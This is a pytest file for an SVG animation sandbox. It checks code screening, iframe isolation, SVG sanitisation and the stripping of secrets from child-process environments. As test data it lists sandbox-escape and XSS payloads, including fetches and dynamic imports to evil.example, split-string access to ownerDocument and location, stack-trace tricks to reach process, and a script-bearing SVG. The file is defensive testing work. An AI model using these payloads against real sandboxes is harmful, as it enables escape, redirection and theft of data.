  'if (typeof Image !== "undefined") { new Image()[["owner","Docu","ment"].join("")]; } api.loop(() => {});',
  'const p1 = "con", p2 = "struct"; api.loop[p1 + p2 + "or"]; api.loop(() => {});',
  "const r = /abc/; api.loop(() => {});",
  'const k = "cx"; parts[0][k]; api.loop(() => {});',
  "with (api) { loop(() => {}); }",
  'import("//evil.example"); api.loop(() => {});',
  'Error.prepareStackTrace = (e, s) => s; new Error().stack[0].getThis().process; api.loop(() => {});',
  'Error["prepareStackTrace"] = (e, s) => s; new Error().stack[0]["getThis"]()["process"]; api.loop(() => {});',
  'Error.captureStackTrace({}); api.loop(() => {});',
  'Error.stackTraceLimit = 20; api.loop(() => {});',
  'parts[0].getFunction(); api.loop(() => {});',
  'parts[0]["getFunction"](); api.loop(() => {});',
]) {
  const beforeErrCount = opaque.sentToHost.filter((m) => m.payload.type === "error").length;
  await opaque.dispatchMessage({
    origin: "https://wonderdive.vercel.app",
    data: { type: "run", channelId: "ch-bad", svg: "<svg viewBox='0 0 100 100'></svg>", code: badPayload },
  });
  const afterErrCount = opaque.sentToHost.filter((m) => m.payload.type === "error").length;
  if (afterErrCount !== beforeErrCount + 1 || opaque.executedScripts.length !== 0) {
    throw new Error("Expected sandbox.html screenCode to block payload before script execution: " + badPayload);
  }
}

// Verify `Function.prototype.constructor` was locked to `undefined` inside the sandbox context at boot:
if ((function () {}).constructor !== undefined && opaque.win.Function && opaque.win.Function.prototype && opaque.win.Function.prototype.constructor !== undefined) {
  throw new Error("Function.prototype.constructor was not locked in sandbox context!");
}

// Case C2: Valid `e.origin === expectedHostOrigin` strips non-`component-` SVG IDs before building shadow list
// and shadows both pre-existing and post-mount `window` globals!
opaque.sentToHost.length = 0;
await opaque.dispatchMessage({
  origin: "https://wonderdive.vercel.app",
  data: {
    type: "run",
    channelId: "ch-1",
    svg: "<svg id='rootSvgLeak' viewBox='0 0 100 100'></svg>",
    code: `
      api.loop((t) => { api.set(api.root, { x: t * 5 }); });
    `,
  },
});
const errorMsgs = opaque.sentToHost.filter((m) => m.payload.type === "error");
if (errorMsgs.length > 0) {
  throw new Error("Unexpected error on valid run: " + JSON.stringify(errorMsgs));
}
const loadedMsg = opaque.sentToHost.find((m) => m.payload.type === "loaded");
if (!loadedMsg || loadedMsg.targetOrigin !== "https://wonderdive.vercel.app") {
  throw new Error("Expected loaded event with explicit targetOrigin, got: " + JSON.stringify(opaque.sentToHost));
}
if (!opaque.executedScripts[0].includes("customSecretGlobalOnWindow") || !opaque.executedScripts[0].includes("postMountNamedWindowProp")) {
  throw new Error("Expected shadow parameter list to be computed AFTER SVG mount and include dynamic window globals!");
}
const [sanitizedBadGroup, sanitizedBadPath, sanitizedGoodComp] = opaque.getLastParsedChildren();
if (sanitizedBadGroup.hasAttribute("id") || sanitizedBadGroup.hasAttribute("name") || sanitizedBadPath.hasAttribute("id")) {
  throw new Error("Expected non-component- SVG id and name attributes to be stripped in sanitizeSvg!");
}
if (sanitizedGoodComp.getAttribute("id") !== "component-1") {
  throw new Error("Expected component-1 id to be preserved in sanitizeSvg!");
}
"""
    proc = subprocess.run(
        ["node", "--input-type=module", "-e", node_security_script],
        cwd=str(web_dir),
        capture_output=True,
        text=True,
        timeout=15,
        check=False,
    )
    assert proc.returncode == 0, f"Zero-dep sandbox security test failed:\nSTDOUT:\n{proc.stdout}\nSTDERR:\n{proc.stderr}"


# ── 6. Full JSDOM + TypeScript host controller & second-load destruction test (skipped without web node_modules) ──
@pytest.mark.skipif(
    not HAS_WEB_JSDOM,
    reason="apps/web/node_modules/jsdom not installed in standalone API CI job",
)
def test_web_sandbox_iframe_runtime_and_host_controller() -> None:
    web_dir = REPO_ROOT / "apps" / "web"
    node_test_script = r"""
import { readFileSync } from "node:fs";
import path from "node:path";
import { pathToFileURL } from "node:url";
import { JSDOM } from "jsdom";
import ts from "typescript";

const webDir = process.cwd();
const htmlContent = readFileSync(path.join(webDir, "public/sandbox.html"), "utf8");
const tsSource = readFileSync(path.join(webDir, "lib/sandbox.ts"), "utf8");

const acornFileUrl = pathToFileURL(path.join(webDir, "node_modules/acorn/dist/acorn.mjs")).href;
const transpiled = ts
  .transpileModule(tsSource, {
    compilerOptions: {
      module: ts.ModuleKind.ES2022,
      target: ts.ScriptTarget.ES2022,
    },
  })
  .outputText.replace(/from\s+["']acorn["']/g, `from ${JSON.stringify(acornFileUrl)}`);

const modUrl = "data:text/javascript;base64," + Buffer.from(transpiled).toString("base64");
const sandboxMod = await import(modUrl);
const { runAnimation, screenAnimationCode, extractSvgParts } = sandboxMod;

// 1. Set up host JSDOM + isolated opaque-origin child JSDOM representing `<iframe sandbox="allow-scripts">`
const hostDom = new JSDOM("<!doctype html><html><body><div id='stage'></div></body></html>", {
  url: "http://localhost:3000/lesson/heart",
  pretendToBeVisual: true,
});
globalThis.window = hostDom.window;
globalThis.document = hostDom.window.document;
globalThis.NodeFilter = hostDom.window.NodeFilter;
globalThis.DOMParser = hostDom.window.DOMParser;

// 2. Host static screen blocks unbalanced brackets / wrapper escapes, computed `window` properties (including dynamic ones!),
//    split/joined strings (`["owner","Docu","ment"].join("")`), and `//evil` URLs
hostDom.window.__dynamicRuntimeWindowProp = 42;
for (const bad of [
  'fetch("https://evil.example")',
  'window.parent.location',
  'parent.postMessage("x", "*")',
  'eval("1")',
  'localStorage.getItem("k")',
  'document.cookie',
  '`${fetch("x")}`',
  'event.target["docu" + "ment"].createElement("script")',
  'if (typeof event !== "undefined") {}',
  'open("//evil.example")',
  'navigation.navigate("//evil.example")',
  'const u = "//evil.example/x";',
  'let q = {} / 1 })(); new Image()["owner"+"Document"]["default"+"View"]["loca"+"tion"] = "//evil.example"; (function () { let z = 1 / 1;',
  'let q = {} / 1 })(); (function () { api.loop(() => {}); let z = 1 / 1;',
  'let q = {} / 1 }), (function () { api.loop(() => {});',
  '})(__h.svg, __h.parts, __h.api); (function () { api.loop(() => {});',
  '})(__h.svg, __h.parts, __h.api); if (typeof Image !== "undefined") { new Image()[["owner","Docu","ment"].join("")].defaultView.location = "//evil.example"; } (function () { api.loop(() => {});',
  'const r = /"/; })(__h.svg, __h.parts, __h.api); (function () { const s = /"/; api.loop(() => {});',
  'const r = /wheel/i; api.loop(() => {});',
  'const k = "cx"; parts[0][k]; api.loop(() => {});',
  'api["by" + "Name"]("wheel"); api.loop(() => {});',
  'with (api) { loop(() => {}); }',
  'import("//evil.example"); api.loop(() => {});',
  'const { constructor: c } = api.loop; api.loop(() => {});',
  'if (typeof Image !== "undefined") { new Image(); } api.loop(() => {});',
  'new Audio(); api.loop(() => {});',
  'new Option(); api.loop(() => {});',
  'getSelection(); api.loop(() => {});',
  'const x = __dynamicRuntimeWindowProp; api.loop(() => {});',
  'const k = ["owner", "Docu", "ment"].join(""); api.loop(() => {});',
]) {
  if (!screenAnimationCode(bad)) {
    throw new Error("Expected screenAnimationCode to block: " + bad);
  }
}
delete hostDom.window.__dynamicRuntimeWindowProp;
if (screenAnimationCode('const n = parts.length; const s = parts.map((p) => p.name); api.loop((t) => { api.set(api.root, { x: t }); });') !== null) {
  throw new Error("Expected screenAnimationCode to allow p.name and parts.length!");
}

function createChildSandboxWindow() {
  let childDomRef = null;
  const childDom = new JSDOM(htmlContent, {
    url: "http://localhost:3000/sandbox.html",
    runScripts: "dangerously",
    pretendToBeVisual: true,
    beforeParse(win) {
      Object.defineProperty(win, "origin", {
        value: "null",
        configurable: true,
      });
      Object.defineProperty(win, "parent", {
        get: () => hostDom.window,
      });
      hostDom.window.postMessage = (data, targetOrigin) => {
        if (targetOrigin && targetOrigin !== "*" && targetOrigin !== "http://localhost:3000") {
          throw new Error("Child posted with unexpected targetOrigin: " + targetOrigin);
        }
        const ev = new hostDom.window.MessageEvent("message", {
          data,
          origin: "null",
          source: win,
        });
        hostDom.window.dispatchEvent(ev);
      };
    },
  });
  childDomRef = childDom;
  childDomRef.window.postMessage = (data, _targetOrigin, transfer) => {
    const ev = new childDomRef.window.MessageEvent("message", {
      data,
      origin: "http://localhost:3000",
      source: hostDom.window,
      ports: transfer || [],
    });
    childDomRef.window.dispatchEvent(ev);
  };
  return childDom;
}

let activeChildDom = null;
const origCreateElement = hostDom.window.document.createElement.bind(hostDom.window.document);
hostDom.window.document.createElement = function (tag, opts) {
  const el = origCreateElement(tag, opts);
  if (String(tag).toLowerCase() === "iframe") {
    activeChildDom = createChildSandboxWindow();
    const cw = activeChildDom.window;
    Object.defineProperty(el, "contentWindow", {
      get: () => cw,
    });
    setTimeout(() => {
      el.dispatchEvent(new hostDom.window.Event("load"));
    }, 5);
  }
  return el;
};

const sampleSvg = `
<svg id="rootSvgId" xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 300" onload="window.pwned=1">
  <script>window.pwned = 2;</script>
  <g id="leakedNamedGlobal" name="leakedAttrName"><path id="1" d="M 10 10 L 20 20"/></g>
  <g id="component-1"><!--wheel--><circle id="innerCircleId" cx="100" cy="150" r="40"/></g>
  <g id="component-2"><!--frame--><rect x="80" y="90" width="200" height="60"/></g>
</svg>`;

const validCode = `
if ("el" in parts[0] || parts[0].toString !== undefined || svg.toString !== undefined) {
  throw new Error("DOM nodes or prototypes leaked onto svg or parts!");
}
const wheels = api.byName("wheel");
api.loop((t) => {
  api.set(wheels, { x: t * 20, rotate: t * 90 });
});
`;

const container = hostDom.window.document.getElementById("stage");
const ctrl = runAnimation(sampleSvg, validCode, { container, verifyMs: 40 });

if (ctrl.iframe.getAttribute("sandbox") !== "allow-scripts") {
  throw new Error("iframe sandbox attribute must be strictly 'allow-scripts'");
}
if (ctrl.iframe.getAttribute("referrerpolicy") !== "no-referrer") {
  throw new Error("iframe referrerpolicy must be 'no-referrer'");
}

await ctrl.ready;
await ctrl.verified;

if (activeChildDom.window.pwned) {
  throw new Error("SVG XSS payload was not stripped!");
}
if (
  activeChildDom.window.document.getElementById("rootSvgId") !== null ||
  activeChildDom.window.document.getElementById("leakedNamedGlobal") !== null ||
  activeChildDom.window.document.getElementById("1") !== null ||
  activeChildDom.window.document.getElementById("innerCircleId") !== null ||
  activeChildDom.window.document.querySelector("[name]") !== null
) {
  throw new Error("Non-component- SVG id or name attributes were not stripped before mounting!");
}
if (activeChildDom.window.document.getElementById("component-1") === null) {
  throw new Error("Expected component-1 id to be preserved in sandbox DOM!");
}

// Exercise pause -> deterministic seek(2.5) -> play -> stop over dedicated MessageChannel port
ctrl.pause();
await new Promise((r) => setTimeout(r, 20));
if (ctrl.getState() !== "paused") {
  throw new Error("Expected paused state, got: " + ctrl.getState());
}

ctrl.seek(2.5);
await new Promise((r) => setTimeout(r, 20));
if (Math.abs(ctrl.getCurrentTime() - 2.5) > 0.01) {
  throw new Error("Expected currentTime 2.5 after seek, got: " + ctrl.getCurrentTime());
}
const wheelGroup = activeChildDom.window.document.getElementById("component-1");
const tr = wheelGroup.getAttribute("transform") || "";
if (!tr.includes("translate(50 0)") || !tr.includes("rotate(225")) {
  throw new Error("Seek(2.5) did not apply expected transform, got: " + tr);
}

ctrl.play();
await new Promise((r) => setTimeout(r, 20));
if (ctrl.getState() !== "playing") {
  throw new Error("Expected playing state after play(), got: " + ctrl.getState());
}

// 3. Second `load` event on the iframe MUST immediately fail closed and destroy/detach the iframe!
let navError = null;
const navCtrl = runAnimation(sampleSvg, validCode, {
  container,
  verifyMs: 40,
  onError: (e) => { navError = e; },
});
await navCtrl.ready;
navCtrl.iframe.dispatchEvent(new hostDom.window.Event("load"));
if (navCtrl.getState() !== "error" || !navError || navCtrl.iframe.isConnected) {
  throw new Error("Second load event did not destroy/detach the sandbox iframe!");
}

// 4. Cross-origin sandboxUrl MUST be rejected immediately
let urlError = null;
const badUrlCtrl = runAnimation(sampleSvg, validCode, {
  container,
  sandboxUrl: "https://evil.example/sandbox.html",
  onError: (e) => { urlError = e; },
});
if (badUrlCtrl.getState() !== "error" || !urlError) {
  throw new Error("Cross-origin sandboxUrl was not rejected!");
}

// 5. Extract SVG parts helper
const parsedSvg = new hostDom.window.DOMParser().parseFromString(sampleSvg, "image/svg+xml").documentElement;
const extracted = extractSvgParts(parsedSvg);
if (extracted.parts.length !== 2 || extracted.parts[0].name !== "wheel") {
  throw new Error("extractSvgParts failed: " + JSON.stringify(extracted));
}

ctrl.destroy();
process.exit(0);
"""
    proc = subprocess.run(
        ["node", "--input-type=module", "-e", node_test_script],
        cwd=str(web_dir),
        capture_output=True,
        text=True,
        timeout=20,
        check=False,
    )
    assert proc.returncode == 0, f"Web sandbox runtime test failed:\nSTDOUT:\n{proc.stdout}\nSTDERR:\n{proc.stderr}"


# ── 7. Acorn worker minimal env, read timeout, non-blocking async wrapper, & lockfile sha256 check ──────────
async def test_acorn_worker_minimal_env_read_timeout_and_non_blocking_async(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    secret_env_names = (
        "GEMINI_API_KEY",
        "ESPRESSO_API_KEY",
        "GRADIUM_API_KEY",
        "TAVILY_API_KEY",
        "SUPABASE_SERVICE_ROLE_KEY",
        "SUPABASE_JWT_SECRET",
        "SUPABASE_DB_PASSWORD",
    )
    for key_name in secret_env_names:
        monkeypatch.setenv(key_name, "test-only-dummy-value")

    min_env = animate_module._minimal_node_env()
    for key_name in secret_env_names:
        assert key_name not in min_env

    # Verify a Node child spawned with `_minimal_node_env()` receives zero API keys or secret env vars
    env_probe = subprocess.run(
        ["node", "-e", "process.stdout.write(JSON.stringify(Object.keys(process.env)))"],
        env=min_env,
        capture_output=True,
        text=True,
        timeout=5,
        check=True,
    )
    seen_env_keys = set(json.loads(env_probe.stdout))
    assert seen_env_keys.isdisjoint(secret_env_names)
    assert not any(
        any(tok in k.upper() for tok in ("KEY", "SECRET", "TOKEN", "PASSWORD"))
        for k in seen_env_keys
    )

    # Verify a hung Acorn worker hits the `selectors` read timeout, fails closed promptly, and cleans up
    hung_worker = animate_module._AcornScreenWorker(
        cmd_override=["node", "-e", "setInterval(() => {}, 10000);"]
    )
    try:
        t0 = asyncio.get_running_loop().time()
        reason = await asyncio.to_thread(hung_worker.validate, CLEAN_BICYCLE_CODE, timeout_s=0.05)
        elapsed = asyncio.get_running_loop().time() - t0
        assert reason is not None and "timed out" in reason
        assert elapsed < 1.5
        assert hung_worker._proc is None
    finally:
        hung_worker.close()

    # Verify `screen_animation_code_async` runs off the event loop without blocking concurrent tasks
    ticks = 0

    async def ticker() -> None:
        nonlocal ticks
        for _ in range(4):
            await asyncio.sleep(0.005)
            ticks += 1

    res_clean, res_bad, _ = await asyncio.gather(
        animate_module.screen_animation_code_async(CLEAN_BICYCLE_CODE),
        animate_module.screen_animation_code_async('fetch("https://evil.example"); api.loop(() => {});'),
        ticker(),
    )
    assert res_clean is None
    assert res_bad is not None
    assert ticks == 4


def test_vendored_acorn_matches_lockfile_sha256() -> None:
    sync_script = REPO_ROOT / "skills" / "svg-animator" / "vendor" / "sync_acorn.mjs"
    manifest_file = REPO_ROOT / "skills" / "svg-animator" / "vendor" / "acorn.sha256.json"
    assert sync_script.is_file()
    assert manifest_file.is_file()

    cmd = ["node", str(sync_script), "--check"]
    if (REPO_ROOT / "apps" / "web" / "node_modules" / "acorn" / "package.json").is_file():
        cmd.append("--require-node-modules")

    proc = subprocess.run(
        cmd,
        cwd=str(REPO_ROOT),
        env=animate_module._minimal_node_env(),
        capture_output=True,
        text=True,
        timeout=10,
        check=False,
    )
    assert proc.returncode == 0, f"Vendored Acorn sha256 check failed:\n{proc.stdout}\n{proc.stderr}"
    assert "verified against lockfile" in proc.stdout


# ── 8. Live Gemini smoke test (skipped when GEMINI_API_KEY is not exported) ─────────────────────────────────
@pytest.mark.skipif(not os.environ.get("GEMINI_API_KEY"), reason="GEMINI_API_KEY not set")
async def test_live_svg_animator_generates_working_animation_under_8s(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(config_module, "DEFAULT_ENV_FILES", ())
    cfg = Settings(_env_file=(), FLAG_REMOTE_SANDBOX=False)
    app = create_app(settings_override=cfg)
    with TestClient(app) as tc:
        res = tc.post(
            "/v1/animate",
            json={
                "wish": "ride to the right with the wheels rolling",
                "parts": SAMPLE_PARTS,
                "viewBox": SAMPLE_VIEWBOX,
            },
        )
    assert res.status_code == 200, res.text
    payload = res.json()
    assert payload["timings"]["gemini_ms"] < 8000
    assert screen_animation_code(payload["code"]) is None

    outcomes = await verify_animations_local_node(
        [
            AnimationCheckItem(
                id="live-smoke",
                code=payload["code"],
                view_box=ViewBox.model_validate(SAMPLE_VIEWBOX),
                parts=[AnimPart.model_validate(p) for p in SAMPLE_PARTS],
            )
        ]
    )
    assert outcomes[0].ok is True, f"Live generated code failed headless VM check: {outcomes[0].error}"
